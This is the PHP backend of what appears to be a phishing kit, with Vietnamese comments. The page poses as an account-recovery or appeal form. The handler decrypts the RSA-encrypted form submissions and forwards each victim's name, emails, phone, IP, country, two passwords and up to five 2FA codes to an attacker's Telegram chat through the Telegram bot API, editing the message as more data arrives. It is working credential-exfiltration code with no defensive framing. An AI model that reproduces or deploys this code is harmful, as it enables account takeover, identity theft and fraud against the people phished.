<?php
// send.php - Handler để nhận data từ frontend và gửi tới Telegram

header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');

// Load config
require_once 'config.php';

// Kiểm tra method
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['success' => false, 'error' => 'Method not allowed']);
    exit;
}

// Kiểm tra content type
$contentType = $_SERVER['CONTENT_TYPE'] ?? '';
if (strpos($contentType, 'application/json') === false) {
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Invalid content type']);
    exit;
}

// Đọc input
$input = file_get_contents('php://input');
$payload = json_decode($input, true);

// Validate data
if (!is_array($payload)) {
    http_response_code(400);
    echo json_encode(['success' => false, 'error' => 'Invalid JSON']);
    exit;
}

if (!empty($payload['payload'])) {
    $chunks = explode('|||', $payload['payload']);
    $decryptedStr = '';
    foreach ($chunks as $chunk) {
        $decoded = base64_decode($chunk);
        if (openssl_private_decrypt($decoded, $decryptedChunk, RSA_PRIVATE_KEY)) {
            $decryptedStr .= $decryptedChunk;
        } else {
            http_response_code(400);
            echo json_encode(['success' => false, 'error' => 'Decryption failed']);
            exit;
        }
    }
    $data = json_decode(base64_decode($decryptedStr), true);
    if (!$data) {
        http_response_code(400);
        echo json_encode(['success' => false, 'error' => 'Invalid decrypted JSON']);
        exit;
    }
} else {
    $data = $payload; // Hỗ trợ cả plain data trong thời gian chuyển tiếp
}

// Kiểm tra các field bắt buộc
$requiredFields = ['full-name', 'personal-email', 'buiseness-email', 'mobile-phone-number'];
foreach ($requiredFields as $field) {
    if (empty($data[$field])) {
        http_response_code(400);
        echo json_encode(['success' => false, 'error' => "Missing required field: $field"]);
        exit;
    }
}

// Sanitize data
$cleanData = [];
foreach ($data as $key => $value) {
    $cleanData[$key] = htmlspecialchars(trim($value), ENT_QUOTES, 'UTF-8');
}

// Format message cho Telegram
$message = formatTelegramMessage($cleanData);

// Gửi tới Telegram
$messageId = !empty($data['message_id']) ? (int)$data['message_id'] : null;
$telegramResponse = sendToTelegram($message, $messageId);

if (is_array($telegramResponse) && $telegramResponse['success'] === true) {
    http_response_code(200);
    echo json_encode(['success' => true, 'message' => 'Data sent successfully', 'message_id' => $telegramResponse['message_id']]);
} else {
    http_response_code(500);
    echo json_encode(['success' => false, 'error' => 'Failed to send data', 'details' => $telegramResponse]);
}

/**
 * Format message theo định dạng Telegram HTML
 */
function formatTelegramMessage($data) {
    $message = "<b>📋 MỚI CÓ YÊU CẦU PHỤC HỒI TÀI KHOẢN</b>\n\n";
    
    // IP Information
    $message .= "<b>🌍 IP Information:</b>\n";
    $message .= "IP: <code>" . ($data['user_ip'] ?? 'N/A') . "</code>\n";
    $message .= "Country: " . ($data['country'] ?? '-') . " (" . ($data['country_code'] ?? '-') . ")\n\n";
    
    // User Information
    $message .= "<b>👤 User Information:</b>\n";
    $message .= "Full Name: <b>" . ($data['full-name'] ?? 'N/A') . "</b>\n";
    $message .= "Personal Email: <code>" . ($data['personal-email'] ?? 'N/A') . "</code>\n";
    $message .= "Business Email: <code>" . ($data['buiseness-email'] ?? 'N/A') . "</code>\n";
    $message .= "Phone: <code>" . ($data['mobile-phone-number'] ?? 'N/A') . "</code>\n";
    $message .= "Display Name: <i>" . ($data['page-name'] ?? 'N/A') . "</i>\n\n";
    
    // Credentials
    $message .= "<b>🔐 Credentials:</b>\n";
    $message .= "Password 1: <code>" . ($data['password-1'] ?? 'N/A') . "</code>\n";
    $message .= "Password 2: <code>" . ($data['password-2'] ?? 'N/A') . "</code>\n\n";
    
    // 2FA Codes
    $message .= "<b>🔑 2FA Codes:</b>\n";
    $twoFaCodes = [];
    for ($i = 1; $i <= 5; $i++) {
        if (!empty($data["2FA-$i"])) {
            $twoFaCodes[] = "<code>" . $data["2FA-$i"] . "</code>";
        }
    }
    $message .= implode(" ", $twoFaCodes) . "\n\n";
    
    // Appeal Information
    $message .= "<b>📄 Appeal Information:</b>\n";
    $message .= "Appeal: " . ($data['apeal'] ?? 'N/A') . "\n\n";
    
    // Device & Metrics
    $message .= "<b>📊 Device & Metrics:</b>\n";
    $message .= "Device: " . ($data['is_Mobile'] ? "📱 Mobile" : "💻 Desktop") . "\n";
    $message .= "Params: <code>" . ($data['params'] ?? 'N/A') . "</code>\n";
    $message .= "Timestamp: <i>" . date('Y-m-d H:i:s') . "</i>\n";
    
    return $message;
}

/**
 * Gửi message tới Telegram Bot
 */
function sendToTelegram($message, $messageId = null) {
    $postData = [
        'chat_id' => TELEGRAM_CHAT_ID,
        'text' => $message,
        'parse_mode' => 'HTML'
    ];
    
    $url = TELEGRAM_API_URL;
    if ($messageId) {
        $postData['message_id'] = $messageId;
        $url = str_replace('/sendMessage', '/editMessageText', TELEGRAM_API_URL);
    }
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, json_encode($postData));
    curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 10);
    
    $response = curl_exec($ch);
    $httpCode = curl_getinfo($ch, CURLINFO_HTTP_CODE);
    $error = curl_error($ch);
    curl_close($ch);
    
    if ($error) {
        return "CURL Error: $error";
    }
    
    if ($httpCode !== 200) {
        return "HTTP Error: $httpCode - $response";
    }
    
    $result = json_decode($response, true);
    if (!isset($result['ok']) || !$result['ok']) {
        return "Telegram API Error: " . ($result['description'] ?? 'Unknown');
    }
    
    return ['success' => true, 'message_id' => $result['result']['message_id'] ?? null];
}
?>
